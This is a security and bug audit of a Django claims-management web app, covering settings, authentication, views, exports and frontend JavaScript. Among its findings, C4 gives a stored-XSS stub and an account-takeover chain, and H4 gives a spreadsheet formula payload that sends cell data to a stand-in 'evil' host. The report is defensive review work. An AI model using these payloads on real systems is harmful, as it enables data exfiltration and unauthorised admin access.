# EBIL_CLAIMS: Problems Report

Review date: 2026-11-30. Scope: every hand-written file in the repo (Django settings, models, views, serializers, URLs, migrations, Dockerfile, requirements, all templates and page JS). Vendored minified libraries were not reviewed.

Paths are relative to the repo root. Line numbers match the working tree at review time, including uncommitted changes.

**Severity**
- **Critical**: exploitable now, or will break the app or lose data.
- **High**: a real bug users will hit, or a significant security weakness.
- **Medium**: wrong behaviour in specific situations.
- **Low**: minor bugs, hygiene, or latent risk.

---

## Critical

### C1. `DEBUG = True` is hard-coded, and `ALLOWED_HOSTS` accepts any host
- **Where:** `EBIL_CLAIMS/EBIL_CLAIMS/settings.py:25-26`, `:29`. This is an uncommitted change: the old line read `DEBUG` from the environment.
- **Problem:** Any error shows Django's debug page to whoever triggered it. That page includes settings, SQL, local variables and full tracebacks. The `'*'` in `ALLOWED_HOSTS` turns off host-header validation.
- **Knock-on effects:**
  - The custom 400/403/404/500 templates are never used.
  - `SESSION_COOKIE_SECURE` (line 37) evaluates to False.
  - The DEBUG-gated bulk-insert endpoint is open (see H9).
  - Because the forgot-password JS dumps `xhr.responseText` into a popup, an anonymous user can get the debug page there (see M21).
- **Note on the commented-out line 25:** `os.getenv('DEBUG', 'False') == True` compares a string with a bool, so it is always False. The original committed line (`== 'True'`) was correct.

### C2. Setting `DEBUG = False` will break every DRF view
- **Where:** `EBIL_CLAIMS/EBIL_CLAIMS/settings.py:231-232`.
- **Problem:** `REST_FRAMEWORK["DEFAULT_RENDERER_CLASSES"]` is set to a plain string, not a list or tuple. DRF imports it as a single class, then tries to iterate over it (`for renderer in self.renderer_classes`).
- **Failure scenario:** As soon as DEBUG is False, every `@api_view` endpoint raises `TypeError: 'type' object is not iterable`. That covers add/update claim, user management and the report pages. Fixing C1 on its own takes the app down.

### C3. The first-time password change endpoint accepts a new password with no checks
- **Where:** `EBIL_CLAIMS/user_accounts/views.py:423-442`.
- **Problem:** The view reads `new_password` and calls `set_password`. It does not:
  - verify the current or temporary password,
  - check that the confirmation matches,
  - run `validate_password`,
  - check that the user is actually a first-time user.
- **Failure scenarios:**
  - Anyone with a logged-in session (an unlocked PC, a stolen session cookie) can POST to `/first-time-password-change/` and take over the account without knowing the password. That makes the old-password check in `change_password` pointless.
  - A POST without `new_password` calls `set_password(None)`, which sets an unusable password and locks the user out.

### C4. Stored XSS in every DataTable
- **Where:**
  - `claim_handling/static/claim_handling/motor_claims.js:196-227`; the same column pattern is in `non_motor_claims.js` and `credit_life_claims.js`
  - `all_pending_claims.js:215-228`
  - `reports_claims_data_page.js:234-245`, `:403-415`, `:572-587`
  - `user_accounts/static/user_accounts/user_management.js:68-83`
  - `user_management.js:81` builds `data-pf="${row.pf}"`
- **Problem:** DataTables 2.0.0 writes cell data with `innerHTML` unless a column uses `render: DataTable.render.text()`. The server stores `name_of_insured`, `notes`, `handler`, user `first_name` and similar fields unsanitised.
- **Failure scenario:** Any logged-in user creates a claim named `<img src=x onerror=...>`. The script runs for every user who opens the pending list, admins included. `CSRF_COOKIE_HTTPONLY=False`, so the script can read the CSRF token and call `/api/create-user/` to create a new Admin account.
- **Related:** the change-confirmation dialog builds its list with `item.innerHTML` using stored values (`motor_claims.js:732`, `non_motor_claims.js:680`, `credit_life_claims.js:712`).

### C5. Every popup on the Non-Motor page throws an error, which leads to duplicate claims
- **Where:** `claim_handling/static/claim_handling/non_motor_claims.js`, lines 159, 404, 607, 616, 630, 652, 1223, 1251 and 1260.
- **Problem:** This file calls `showSwal(...)`, but the function is only defined in `motor_claims.js:127` and `credit_life_claims.js:126`, and neither is loaded on this page. Every call throws `ReferenceError`.
- **Failure scenario:** After a successful "Add claim" POST, line 1223 throws before the form reset, table reload and dialog close run. The dialog stays open, the user thinks the save failed and clicks Save again, creating a duplicate claim.
- **Other effects:**
  - Save warnings such as "No changes made" and "Closed without closure date" never appear.
  - Load errors never appear.
  - Server validation errors are swallowed.

### C6. Secrets and the dev environment are baked into the Docker image
- **Where:** `Dockerfile:17`, `:20`. There is no `.dockerignore`.
- **Problem:** `COPY . /app/` copies everything into the image:
  - `EBIL_CLAIMS/.env` (database password, email password, SECRET_KEY)
  - `EBIL_CLAIMS/db.sqlite3`
  - the Windows virtualenv `EBIL_1.1_ENV/`
  - `.idea/` (including `dataSources*.xml`)
  - `dump_or_test.py` (see C7)
- **Effects:** Anyone with access to the image or registry gets the production credentials. The production container also runs `manage.py runserver` (line 26), which Django says must not be used in production: it is single-process, unhardened and has no timeouts. No WSGI server such as gunicorn is in `requirements.txt`.

### C7. A scratch script deletes every claim
- **Where:** `dump_or_test.py:20-22`, at the repo root. It is gitignored but present on disk and copied into the Docker image.
- **Problem:** Running the file executes `Claim.objects.all().delete()` against whatever database `.env` points to. When `USE_LOCAL_DB` is not `"True"`, that is the Supabase production database.

---

## High

### H1. Passwords are never validated on the server
- **Where:**
  - `EBIL_CLAIMS/user_accounts/views.py:458-468` (`change_password`)
  - `:423-430` (first-time change)
  - `EBIL_CLAIMS/user_accounts/serializers.py:41-51`, `:53-77` (create and update user)
- **Problem:** `set_password` is called directly, so `AUTH_PASSWORD_VALIDATORS` never run. The length, numeric and common-password rules exist only in JS. `change_password.js:78-82` and `first_time_password_change.js:78-82` don't even enforce the "not all numeric" and "not common" rules that their checklists display.
- **Failure scenarios:**
  - A direct POST can set the password to `1`.
  - Admins can create accounts with one-character passwords.
  - A missing `new_password` results in `set_password(None)`, which leaves an unusable password.

### H2. The forced password change on first login can be skipped
- **Where:** `EBIL_CLAIMS/user_accounts/views.py:390-395`. The enforcement middleware is commented out in `settings.py:82`.
- **Problem:** "First login" is detected by `last_login is None`, but `login()` sets `last_login` immediately. If the user closes the tab or navigates away from the change-password page, they keep the admin-issued or OTP-issued temporary password indefinitely and are never asked again.

### H3. The password-reset OTP flow is weak
- **Where:** `EBIL_CLAIMS/user_accounts/views.py:63-183` and `EBIL_CLAIMS/user_accounts/models.py:19-33`.
- **Problems:**
  - `Otp.is_expired()` and `clear_if_expired()` are never called. The emails and UI say "expires in 10 minutes", but codes never expire.
  - The OTP (line 87) and the temporary password (line 143) are generated with `random`, which is not cryptographically secure. They should use `secrets`.
  - There is no rate limiting on sending or confirming. An attacker can loop send-code then guess indefinitely and email-bomb any user.
  - The responses reveal which emails exist (lines 75-77).
  - SMTP exception text is returned to anonymous clients (lines 114-117).
  - The email says the temporary password is "valid for the next 24 hours only". Nothing enforces that.
  - `Otp.objects.get(...)` at line 132 raises an unhandled `DoesNotExist` (500) when no code exists, and `MultipleObjectsReturned` when two send requests race.
  - `User.objects.get(email__iexact=...)` at lines 73 and 144 raises `MultipleObjectsReturned` (500) when two users share an email. Email is not unique (see M14).
  - If the JS ever sends the code as a JSON number, `otp_input == correct_otp` compares an int with a str and always fails.
  - `send_mail` runs synchronously inside the request (see P6).

### H4. Excel exports allow formula injection
- **Where:** `EBIL_CLAIMS/claim_handling/views.py`, lines 329, 657-662, 986-992 and 1316-1322.
- **Problem:** Every value goes through CSV and is then written with `worksheet.write()`. XlsxWriter's `strings_to_formulas` option is on by default, so any string starting with `=` becomes a live formula.
- **Failure scenario:** A user sets the notes or insured name to `=HYPERLINK("http://evil/?"&A2,"Click")` or a DDE payload. It executes when an analyst opens the exported report.
- **Side effect:** Because everything passes through CSV, all numbers and dates are written as text, so Excel cannot sum or sort the amount columns.

### H5. Non-Motor detail edits are silently lost
- **Where:** `EBIL_CLAIMS/claim_handling/serializers.py:97-100`.
- **Problem:** `ClaimNon_MotorSerializer.update()` sets attributes on `detail_instance` but never calls `detail_instance.save()`. The Motor and Credit-Life versions do call it.
- **Failure scenario:** Editing a claim's `cover_type` returns 200 OK and shows success, but nothing is persisted.

### H6. `update_claim` trusts the category sent by the client
- **Where:** `EBIL_CLAIMS/claim_handling/views.py:2185-2240` and `serializers.py:39-49`, `:116-126`.
- **Problem:** The serializer is chosen from `request.data['category']`, not from the stored claim. `fields='__all__'` makes `category`, `tat_cl` and `tat_dv` writable.
- **Failure scenarios:**
  - A PATCH with `category: "Motor"` on a Credit-Life claim changes its category and calls `MotorDetail.objects.get_or_create(claim=...)`. That creates a motor-detail row with empty required fields (validation is bypassed), and the old credit-life row is left orphaned.
  - Clients can write TAT values directly.
  - There is no optimistic-concurrency check. `last_updated_at` is returned but never compared, so two users editing the same claim overwrite each other.
  - Any authenticated user (Admin or Sub-Admin) can edit any claim; there are no role checks in `claim_handling`.

### H7. Cleared date fields can never be saved
- **Where:** `claim_handling/static/claim_handling/motor_claims.js:501-511` (`createPatchPayload`), and the same code in the other two category pages.
- **Problem:** When a date input is cleared, the PATCH sends `""`. I tested DRF's `DateField(allow_null=True)`: it rejects `""` with "Date has wrong format".
- **Failure scenario:** A user removes a wrong `closure_date` or `date_dv_issued` and gets a 400. Dates can only be changed, never removed.

### H8. Trend charts plot values under the wrong months
- **Where:** `claim_handling/static/claim_handling/reports_trends_page.js:69-74` and `EBIL_CLAIMS/claim_handling/views.py:177-189`.
- **Problem:** The JS maps the data by array position onto the 12 month labels. The view only returns months that have data, and the lodged/closed list adds closure-only months after all lodged months, out of order.
- **Failure scenario:** If data starts in March, March's figures appear under "Jan".
- **Related:** the year 2026 is hard-coded in the view (lines 169, 173, 191, 215, 226) and in the chart titles (lines 110, 132, 155, 170). From January 2027 the page will be empty.

### H9. The bulk-insert endpoint is open to every user
- **Where:** `EBIL_CLAIMS/claim_handling/views.py:2614-2665`.
- **Problem:** This endpoint is gated only by `settings.DEBUG`, which is now hard-coded True. Any logged-in user can insert unlimited claims.
- **Other problems:** there is no transaction, so a partial failure leaves half the batch saved. The response has a duplicated key (`created_count` and `created` both hold the count).

### H10. Debug and data-dump endpoints are live
- **Where:** `EBIL_CLAIMS/claim_handling/urls.py:15-16` → `views.py:253-341` (`export_csv_to_excel`) and `:344-387` (`io_testing`).
- **Problem:** `/test-download/` gives any authenticated user an Excel file of the entire `Claim` table, with no filters or role check, built fully in memory. `/io-testing/` is a leftover test endpoint.

### H11. Wrong-category or stale claim IDs cause 500 errors in the report detail endpoints
- **Where:** `EBIL_CLAIMS/claim_handling/views.py:1340-1345`, `:1373-1378`, `:1404-1409`, `:1444-1449`, `:1477-1482`, `:1508-1513`, `:1548-1553`, `:1577-1581` and `:1603-1607`.
- **Problems:**
  - `.get(id=claim_id)` has no `try/except`. A claim that was closed after the table loaded, or a bad ID, raises `DoesNotExist` and returns a 500.
  - `category` is never added to the filter. Requesting a Non-Motor claim through the `Motor` URL returns 200 with all motor fields set to `None`.
- **Frontend impact:** `reports_claims_data_page.js:317-349`, `:487-518` and `:660-692` only close the loading modal on success. Any failure leaves a full-screen spinner that requires a page reload.

### H12. Sorting the Motor table by Sub-status crashes
- **Where:** `EBIL_CLAIMS/claim_handling/views.py:2039`.
- **Problem:** The sort map has `12: "sub-status"` with a hyphen instead of an underscore. Clicking the header raises `FieldError`, the server returns 500 and the page shows "Could not load claims".

### H13. `/admin-directory-page/` has no authentication
- **Where:** `EBIL_CLAIMS/user_accounts/views.py:420-421`.
- **Problem:** The view has no `login_required` and no admin check. Anonymous users can open it. It also passes no context, so role, initials and PF are blank unless the page is rendered from the login POST.

---

## Medium

### Backend logic and data

**M1. Day 0 counts as "Closed" or blank**
- **Where:** `views.py:1368`, `1398`, `1431`, `1472`, `1502`, `1535`, `1572`, `1597`, `1625` (`days_pending or "__Closed__"`) and `:2335`, `:2472` (`... if claim["days_pending"] else ""`).
- **Problem:** A claim lodged today has `days_pending == 0`, which is falsy, so it shows as "__Closed__" or blank.

**M2. "Today" is calculated in UTC instead of Nairobi time**
- **Where:**
  - `claim_handling/validations.py:26-31`: `timezone.now().date()` is the UTC date.
  - `claim_handling/models.py:31-43`: `Cast(Now(), DateField())` gives the UTC date on a UTC Postgres connection.
  - `views.py:1363-1364` and similar lines: `created_at.strftime()` on an aware UTC datetime.
- **Failure scenario:** Between 00:00 and 03:00 EAT, entering today's date is rejected as "in the future". During those hours, days pending is also one day low, and created/updated dates show yesterday.
- **Fix direction:** use `timezone.localdate()` and `localtime()`.
- **Related:** `validate_time` is also attached to the `DateTimeField`s `created_at` and `updated_at` (`models.py:94-95`). Comparing a datetime with a date raises `TypeError` if `full_clean()` is ever called.

**M3. Pagination is not stable**
- **Where:** `views.py:1705`, `1800`, `1898`, `1996`, `2093`, `2322`, `2459`.
- **Problem:** `order_by(order_field)` sorts on non-unique columns (handler, branch, dates) with no `id` tie-breaker. With OFFSET pagination, rows can repeat or disappear between pages.

**M4. Page views return a DRF 403 instead of redirecting to the login page**
- **Where:** `views.py:78-80`, `159-161`, `166-168`.
- **Problem:** The three report pages use `@api_view` with `IsAuthenticated`. A user whose session has expired gets a raw DRF 403 response instead of the login page.

**M5. A dead URL route with a duplicate name**
- **Where:** `claim_handling/urls.py:28` vs `:53`.
- **Problem:** `update_claim/<int:claim_id>/` maps to `views.update_claim(request, pk)`. The keyword doesn't match, so any call raises `TypeError` (500). The route also reuses the name `update_claim`, which makes `reverse('update_claim')` ambiguous.

**M6. `search_claim` uses the wrong serializer for mixed results**
- **Where:** `views.py:2708-2724`.
- **Problems:**
  - It picks the serializer from the *first* result's category and uses it for all results. Mixed-category matches either break or return missing nested data.
  - There is no pagination and no length limit (P1).
  - "Not found" is returned as a 400.

**M7. TAT values go stale or negative**
- **Where:** `models.py:101-106` and the serializers.
- **Problems:**
  - `tat_cl` and `tat_dv` are only recalculated when both dates are present. If `closure_date` or `date_dv_issued` is cleared, the old TAT stays.
  - `QuerySet.update()` and `bulk_create` bypass `save()`.
  - There is no cross-field validation: a closure date before the intimation date gives a negative TAT, a loss date after intimation is accepted, and the server accepts "Closed without closure_date".
- **Crash risk:** if `tat_dv` is ever null for every row in a month, `round(None)` at `views.py:223` crashes the trends page.

**M8. A claim and its detail row are not created atomically**
- **Where:** `serializers.py:30-37`, `85-90`, `109-114`.
- **Problem:** `Claim.objects.create` and the detail create are not in a transaction. If the detail insert fails, an orphan `Claim` remains, and it later breaks the exports (see M9).
- **Related:** `registration_number` is upper-cased on create but not on update.

**M9. Exports crash on a claim without detail rows**
- **Where:** `views.py:479-480`, `524`, `567`, `762-783`, and the matching lines in each per-category export branch.
- **Problem:** `claim.motor_details.registration_number` raises `RelatedObjectDoesNotExist` if a claim of that category has no detail row (see M8 and H6). The whole export returns a 500.

**M10. Underwriter performance metrics are inconsistent**
- **Where:** `views.py:80-156`.
- **Problems:**
  - Each underwriter's settlement ratio is paid/closed, but the overall ratio (line 134) is paid/*total*, so the headline figure disagrees with the table.
  - The overall average TAT (line 135) averages the per-underwriter averages, unweighted, and counts underwriters with no closed claims as 0, which drags it down.
  - The page is all-time data, but the chart titles say "2026" (`reports_underwriter_performance.js:131`, `156`, `174`, `198`).
  - The TAT colour bands leave a gap (`reports_underwriter_performance.js:117`, `179-181`).

**M11. Category counts never display**
- **Where:** `views.py:52-75`; template variable at `all_pending_claims.html` card lines ~82/91/101/132.
- **Problem:** No page view passes context, so every `{{ total_pending_* }}` renders blank. Separately, the all-pending cards all use `{{ total_pending_motor_claims }}`, a copy-paste error.

### Auth and users

**M12. Login renders a page from the POST and ignores `?next=`**
- **Where:** `user_accounts/views.py:369-417`.
- **Problems:**
  - There is no rate limiting or lockout, so brute force is unlimited.
  - Admin login renders `admin_directory_page.html` directly from the POST response, with no redirect. Refreshing re-sends the credentials.
  - `?next=` is ignored.
  - The email lookup uses `.first()`, which picks an arbitrary user when emails are duplicated.
- **Similar:** `successful_password_change.html` and `incorrect_current_password.html` are also rendered from POSTs. Refreshing the success page re-posts the old, now wrong, password.

**M13. Usernames change silently and can collide**
- **Where:** `user_accounts/serializers.py:38-39`, `73-74`.
- **Problems:**
  - The username is rebuilt from initials + PF on every update, so editing a name changes the user's login username without telling them.
  - Two different people can get the same username. That raises an uncaught `IntegrityError` (500).

**M14. PF and email are not unique in the database**
- **Where:** `user_accounts/models.py:15` and Django `User.email`.
- **Problem:** PF uniqueness is only checked in the serializer (`serializers.py:27-35`), which is a race condition. Email is never checked for uniqueness, and that causes the H3 and M12 failures.

**M15. Deleting users is unsafe**
- **Where:** `user_accounts/views.py:344-356`.
- **Problems:**
  - It catches every exception and returns `str(e)` with status 405.
  - An admin can delete themselves or the last remaining admin.
  - Users without `more_user_details` (e.g. a `createsuperuser` account) have `pf = null`. The JS builds `/null/` (`user_management.js:259-272`), so those users can never be deleted.
- **Related:** `update_user` lets an admin demote the last admin.

**M16. Users without `more_user_details` get 500s**
- **Where:** `user_accounts/views.py:209`.
- **Problem:** `get_user_name_initials` accesses `user.more_user_details.role` directly, so a superuser without details gets a 500.
- **Related:** `fetch_all_users` (line 243) stacks `user_passes_test` on a DRF view, so a failure returns a 302 redirect where an API should return 403.

### Settings and deployment

**M17. Deployment settings are weak or missing**
- **Where:** `settings.py`.
- **Problems:**
  - `manage.py check --deploy` reports that the current SECRET_KEY is weak (W009).
  - `SECRET_KEY = os.getenv('SECRET_KEY')` becomes `None` silently if the variable is missing.
  - There is no `CSRF_TRUSTED_ORIGINS` or `SECURE_PROXY_SSL_HEADER`. Behind an HTTPS proxy with DEBUG off, the Origin check fails and every POST returns a CSRF 403.
  - There is no `CSRF_COOKIE_SECURE`, `SECURE_SSL_REDIRECT` or HSTS.

**M18. Requirements and imports have problems**
- **Where:**
  - `requirements.txt`, which is UTF-16 encoded.
  - `claim_handling/models.py:5`, which imports `mypy_django_plugin` at runtime.
- **Problems:**
  - Many tools and some CI systems can't read a UTF-16 requirements file.
  - `mypy_django_plugin` is a type-checking dev package, so production depends on `django-stubs` staying installed.
  - There is no WSGI server in requirements.

**M19. `tests.py` queries the database at import time**
- **Where:** `claim_handling/tests.py:5-9`.
- **Problem:** Running `manage.py test` imports this module, which queries and prints every underwriter, against whichever database is configured. There are no real tests in the project.

### Frontend

**M20. Error pages show the wrong content**
- **Where:** `claim_handling/templates/404.html` and `400.html`.
- **Problems:**
  - 404.html is a copy of 403.html ("Access denied", code 403).
  - 400.html contains the 404 content.
  - `400.html:175` is broken HTML: `<a class="brand" href="/" Novact Claims Portal</a>` is missing its `>`.
  - "Go to home" (line 200 in all four files) uses `{{ pending_claims_page }}`, which no error handler provides. It renders as `href=""`, which reloads the failing URL.

**M21. Forgot-password errors leak details and break retries**
- **Where:** `user_accounts/static/user_accounts/forgot_password_page.js:39`, `70-90`.
- **Problems:**
  - It shows raw `xhr.responseText`, which can contain SMTP errors or the DEBUG page.
  - Every failure is reported as "invalid code".
  - `complete` clears the email, so the user cannot retry.
  - "Resend code" only reloads the page.
  - Line 80 logs the server response to the console.

**M22. User-management error handling is broken**
- **Where:** `user_management.js:153`, `157`, `162`.
- **Problems:**
  - `JSON.parse(xhr.responseText)` inside a template string prints `[object Object]` and never shows the DRF validation messages.
  - On an HTML error page it throws, and the popup never appears.
  - The add-user form is wiped on any error.

**M23. Fields show wrong or missing values on the claim pages**
- **Where:**
  - `non_motor_claims.js:384-387`: DV fields are filled from the list row, which doesn't contain them, so they always open as 0.00 or blank and false "changes" are detected after Cancel.
  - `motor_claims.js:438` (and the same line in the other two files): reads `amount_paid` from a details endpoint that never returns it (`views.py:2137-2148`), so it always shows 0.00.
  - `credit_life_claims.js:374`, `740`: reads `currentRowData.trigger` where the key is `claim_trigger`, so the field is always blank.

**M24. Cancel does not restore the claim form correctly**
- **Where:** `motor_claims.js:746-806` (and the same code in the other two files).
- **Problems:**
  - Cancel restores every field except `closureDate`. A forgotten closure date is then sent with the next save.
  - Sub-status options are only rebuilt on a user `change` event (lines 1386-1391). After a programmatic reset or Cancel, the option list goes stale and the value displays blank.
  - `credit_life_claims.js` never fills the sub-status options on first load.

**M25. Buttons can be double-submitted**
- **Where:** `motor_claims.js:522` (confirm changes) and `:1261` (add-claim Save), and the same code in the other two category pages.
- **Problem:** Neither button is disabled while its request is in flight. A double click creates two claims or sends two PATCHes.

**M26. Search floods the server with requests**
- **Where:** `motor_claims.js:279`, `non_motor_claims.js:236`, `credit_life_claims.js:263`, `all_pending_claims.js:281`, `user_management.js:241-244`.
- **Problem:** The handlers are bound to `input keydown keyup change` with no debounce. Every keystroke, including arrow, Shift and Tab, triggers two or three server-side queries, each running two `COUNT`s plus the page query.

**M27. "Legal" rows break the tables**
- **Where:** `reports_claims_data_page.js:177-182`, `all_pending_claims.js:163-168`.
- **Problem:** `changeCategoriesToUserFriendly` returns `undefined` for "Legal", which is a filter option. DataTables pops "Requested unknown parameter" alerts, and double-clicking those rows fails.

**M28. Browser autofill can fill the new-user form**
- **Where:** `user_accounts/templates/user_management.html:180`.
- **Problem:** The temporary-password field uses `autocomplete="off"`, which browsers ignore for password fields. The admin's own saved credentials can be autofilled into the new-user form. It should be `new-password`.

---

## Low

**Backend**
- `views.py:1-45`: duplicate and unused imports. `from multiprocessing import context` is unused and later shadowed. `from rest_framework import request, response` shadows names used in the views.
- `views.py:2152-2179` and `:2670-2693`: `add_new_claim` and `create_claim` are near-identical duplicates.
- `views.py:2193`, `2210`, `2227`: "not found" is returned as 400 instead of 404.
- The motor/non-motor/credit details endpoints return `last_updated_at` as a raw UTC datetime; other endpoints return a formatted local string.
- `views.py:1364`, `1468`, `1568`: the `updated_at` condition checks `created_at` (copy-paste).
- `views.py:673`, `1002`, `1332`: an f-string reuses the same quote type inside, which only works on Python 3.12+. The filename in `Content-Disposition` is unquoted.
- `views.py:127-131`: the comment says "sort by total_claims", but the code sorts by `settlement_ratio`.
- `views.py:1656` and the other DataTables list views: DataTables' "All" option sends `length=-1`, which the server clamps to 1 row.
- `user_accounts/views.py:79-85`: `if user:` is always true, and `except user.DoesNotExist` around a `.delete()` can never trigger.
- `user_accounts/views.py:182`: a missing code returns 405; it should be 400.
- `user_accounts/views.py:283`: `create_user` accepts GET.
- `user_accounts/views.py:505-508`: `admin_contacts_page` is public. Check that this is intended.
- `EBIL_CLAIMS/urls.py:28`, `:31`: `claim_handling.urls` is included twice (`Home/` and `''`), so every page and API exists at two URLs.
- `claim_handling/urls.py:12-14`: the URLs contain `&` and use inconsistent prefixes (`report&analysis` vs `reports&analysis`). `api/search_claim/<str:search_value>` has no trailing slash.
- `claim_handling/forms.py` is empty and `claim_handling/admin.py` is fully commented out, so claims can't be managed in the Django admin.
- `models.py:1-20`: many duplicated and unused imports. `circumstance` has the default `"Testing ENV"`, which leaks into real data whenever the field is omitted.

**Migrations**
- `claim_handling/migrations/0003`–`0021`: the trigram GIN index on `name_of_insured` is added and removed repeatedly (0003/0004, 0005/0006, 0007/0009, 00011/0012, 00015/0016, 00018/0019, 0020/0021). The index isn't declared in `Model.Meta.indexes`, so `makemigrations` drops it every time. **Final state: no index**, so every `icontains` search does a full table scan.
- File names like `00011_…`, `00015_…` and `00018_…` have five digits and sort out of order.
- `claim_handling/migrations/0027` deletes the `MoreUserDetails` and `Otp` tables, and `user_accounts/migrations/0002` recreates them empty. Moving the models between apps without `SeparateDatabaseAndState` dropped all existing role and PF data on any database that had it.
- `0008_backfill_days_pending` backfills a column that `0013` later removes. It is dead weight in every fresh migrate.

**Frontend**
- `motor_claims.js:920` (and the same code in the other category files): commas are stripped only for `sumInsured` and `dvAmount`, so Amount Paid ≥ 1,000 always shows "You have changed this value".
- `formatNumberWithCommas` drops the minus sign. `formatDate(new Date("YYYY-MM-DD"))` parses as UTC, so dates show a day early for users west of UTC.
- `motor_claims.js:568`, `:1305`: `await response.json()` on an HTML error page throws and hides the real error.
- Detail fetch URLs have no trailing slash (`motor_claims.js:367`, `non_motor_claims.js:324`, `credit_life_claims.js:351`), so each request costs an extra 301 redirect.
- `reports_claims_data_page.js:5`: one `searchTimeout` is shared by three search boxes, so they cancel each other.
- `reports_claims_data_page.js:823`, `:882` assign to an undeclared `match`. `motor_claims.js` `createPostPayload` assigns to an undeclared `postPayload`. Both create implicit globals.
- `reports_claims_data_page.js:315`, `485`, `658`: `decodeURIComponent` is used where `encodeURIComponent` was meant.
- `console.table` and `console.log` dump claim data and payloads (`reports_claims_data_page.js:343`, `512`, `686`; `motor_claims.js:546`, `1267-1268`).
- Category-card click navigation is bound twice (`master_template.js:117-124` plus each page script).
- The resize "debounce" uses a 0 ms timeout (`all_pending_claims.js:314`, `motor_claims.js:355`). `user_management.js:18-22` redraws on every resize event.
- The avatar popups close only on `mouseleave` of the popup (`master_template.js:40-44`, `user_management.js:331-340`), so they stick open on touch devices or if the mouse never enters the popup.
- `change_password.js` and `first_time_password_change.js:52-58`: "passwords match" doesn't update when the first field is edited, and two empty fields show as a match. Line 12 has no `input` event, so paste and autofill don't update the rules.
- Several `<label for>` attributes don't match their input ids (`forgot_password_page.html:46`, `:82`; `change_password.html`; `first_time_password_change.html`; `login_page.html:258`). `login_page.html:365` has a stray `</p>`. The password eye toggle is a `<span>`, so keyboard users can't reach it.
- `login_page.js:7-12`: after a Back navigation (bfcache), the submit button stays disabled.
- `first_time_password_change.html:27` hard-codes `aria-label="Signed in as JWPF10231"`, which looks like a real username.
- `admin_contacts.js:15`: the clipboard write has no `.catch`.
- `all_pending_claims.html:137`, `:148`: the 10–15-day legend wording doesn't match the JS thresholds.
- `master_template.html`:
  - line 17: hard-coded `/static/` favicon with the wrong MIME type, bypassing manifest storage
  - line 9: `robots index, follow` on an internal portal
  - line 15: DataTables loads synchronously on every page
  - line 2: `{% load l10n %}` is unused
- Dead or stray assets:
  - `flatpickr.js` and `flatpickr.min.css` are not referenced anywhere.
  - `problem_set_1.pdf` sits in the static folder and is publicly served.
  - `incorrect_current_password.js` and `successful_password_change.js` are empty files but are still loaded.
- Hard-coded "© 2026" and "2026" strings in templates and chart titles.

---

## Memory leaks and performance

**Browser.** I found no real memory leaks in the browser code. DataTables instances are destroyed before re-init, Chart.js charts are created once per page load, and there are no `setInterval`s or growing caches. The client-side problems are request floods (M26) and redundant redraws on resize.

**Server.** Memory and load problems are on the server:

- **P1. Unbounded responses**
  - `view_claim_api` (`views.py:2698-2703`) serializes *every* Motor claim with no pagination.
  - It also has an N+1 query: no `select_related('motor_details')` while the nested serializer reads `motor_details` per row.
  - `search_claim` (`:2708-2724`) and `fetch_all_users` (`user_accounts/views.py:244-280`) are also unpaginated.
- **P2. Exports hold the whole dataset in memory three times**
  - Affected: `download_*_claims` (`views.py:398-1334`) and `export_csv_to_excel` (`:253-341`).
  - The three copies are a `StringIO` CSV, then XlsxWriter's in-memory workbook, then `output.getvalue()` copied into the `HttpResponse`.
  - The querysets are iterated without `.iterator()`, so all model instances are cached as well.
  - With a large claims table, one export spikes worker memory by several times the data size, and runserver is single-process.
  - The CSV round-trip is unnecessary; rows could be written straight to the worksheet.
- **P3. Three queries per table draw**
  - Every list endpoint runs `base_qs.count()` and `filtered_qs.count()` and then the page query on every draw.
  - The counts include the `with_days_pending()` annotation they don't need.
  - Combined with M26, that is 6–9 queries per keystroke.
- **P4. No search index**
  - All searches use `name_of_insured__icontains` (leading-wildcard `LIKE`).
  - The trigram index was removed by the final migration (see Migrations).
  - Every search is a sequential scan.
- **P5. Quadratic loop in the trends view**
  - `views.py:210-213` loops underwriters × rows, which is O(U×N).
  - It is fine at the current size but grows quadratically.
- **P6. Synchronous email sending**
  - Both password-reset steps call SMTP inside the request.
  - A slow mail server blocks the worker, and with runserver that blocks everyone.
